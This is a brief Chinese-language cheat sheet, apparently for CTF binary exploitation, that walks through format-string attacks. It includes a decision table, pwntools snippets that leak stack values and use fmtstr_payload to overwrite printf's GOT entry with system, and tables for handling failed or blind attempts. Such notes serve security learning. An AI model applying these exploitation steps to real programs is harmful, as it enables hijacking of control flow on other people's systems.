## 决策表

| 现象 | 用途 | 下一步 |
| --- | --- | --- |
| `%p` 输出栈值 | 泄漏 | 找偏移与可控位置 |
| `AAAA` 出现在第 N 个 `%p` | 参数定位 | 构造 `%N$n` |
| 可写目标地址 | 任意写 | 改 GOT/返回地址/hook |
| 无回显 | 盲格式化 | 用崩溃/时间/输出长度判 |

## 最小可执行串

```python
from pwn import *
io = process('./BIN')
io.sendline(b'%p.' * 20)
print(io.recvline())
# 找到 0x41414141 或栈地址的位置 N
```

```python
payload = fmtstr_payload(offset, {elf.got['printf']: elf.plt['system']})
```

## 判据

- `hit`：泄漏出可利用地址，或写入后执行流改变
- 写入按字节拆（`%hhn`），注意计数与顺序
- 只泄漏但无法写：`unverified`

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 找不到偏移 | 用 `AAAA.%p` 标记，二分定位 |
| 写入崩 | 地址含 `\x00`/长度问题，调整顺序或改目标 |
| 有过滤 | 换 `%hhn`/`%n`，或编码 |
| 全盲 | 用崩溃地址/输出长度做判据 |
